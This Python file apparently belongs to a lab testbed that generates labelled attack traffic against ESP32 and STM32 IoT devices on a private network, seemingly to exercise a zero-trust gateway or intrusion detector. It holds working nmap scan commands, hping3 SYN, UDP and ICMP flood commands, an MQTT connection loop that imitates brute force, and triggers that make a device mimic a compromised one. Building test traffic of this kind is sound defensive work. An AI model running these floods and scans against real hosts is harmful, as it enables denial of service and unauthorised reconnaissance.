#!/usr/bin/env python3
"""Attack definitions. ESP32 = network attacks from the Pi. STM32 = behavioral
compromise via a mode byte sent to the bridge's command socket."""

import subprocess, socket, time

ESP32_IP = "10.42.0.69"
SUBNET   = "10.42.0.0/24"
CMD_SOCK = "/tmp/stm32_cmd.sock"

def _run(cmd, secs):
    p = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    time.sleep(secs)
    p.terminate()
    try: p.wait(timeout=5)
    except subprocess.TimeoutExpired: p.kill()

def _stm32_mode(m, secs):
    s = socket.socket(socket.AF_UNIX, socket.SOCK_DGRAM)
    s.sendto(m.encode(), CMD_SOCK)
    time.sleep(secs)
    s.sendto(b'N', CMD_SOCK)   # back to normal
    s.close()

# --- ESP32 network attacks (device=esp32-01) ---
def port_scan(secs):   _run(["nmap","-p","1-1000",ESP32_IP], secs)
def full_scan(secs):   _run(["nmap","-A","-T4",ESP32_IP], secs)
def host_sweep(secs):  _run(["nmap","-sn",SUBNET], secs)
def syn_flood(secs):   _run(["hping3","-S","-p","8883","--flood",ESP32_IP], secs)
def udp_flood(secs):   _run(["hping3","--udp","--flood",ESP32_IP], secs)
def icmp_flood(secs):  _run(["hping3","-1","--flood",ESP32_IP], secs)
def mqtt_brute(secs):
    # repeated TLS connects with no client cert -> broker rejects (brute-force pattern)
    end = time.time() + secs
    while time.time() < end:
        subprocess.run(["mosquitto_pub","-h","10.42.0.1","-p","8883",
                        "--cafile","/home/staple1244/ztgw/certs/ca.crt",
                        "-t","ztgw/probe","-m","x"],
                       stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=3)
        time.sleep(0.5)

# --- STM32 behavioral compromise (device=stm32-01) ---
def stm32_rate_spike(secs): _stm32_mode('R', secs)
def stm32_value_drift(secs):_stm32_mode('D', secs)
def stm32_beacon(secs):     _stm32_mode('B', secs)

CATALOG = {
    # name:            (func, device, category, needs_sudo)
    "port_scan":       (port_scan,       "esp32-01", "reconnaissance", True),
    "host_sweep":      (host_sweep,      "esp32-01", "reconnaissance", True),
    "syn_flood":       (syn_flood,       "esp32-01", "dos",            True),
    "udp_flood":       (udp_flood,       "esp32-01", "dos",            True),
    "icmp_flood":      (icmp_flood,      "esp32-01", "dos",            True),
    "mqtt_brute":      (mqtt_brute,      "esp32-01", "brute_force",    False),
    "stm32_rate_spike":(stm32_rate_spike,"stm32-01", "botnet_dos",     False),
    "stm32_value_drift":(stm32_value_drift,"stm32-01","data_integrity",False),
    "stm32_beacon":    (stm32_beacon,    "stm32-01", "c2_beacon",      False),
}
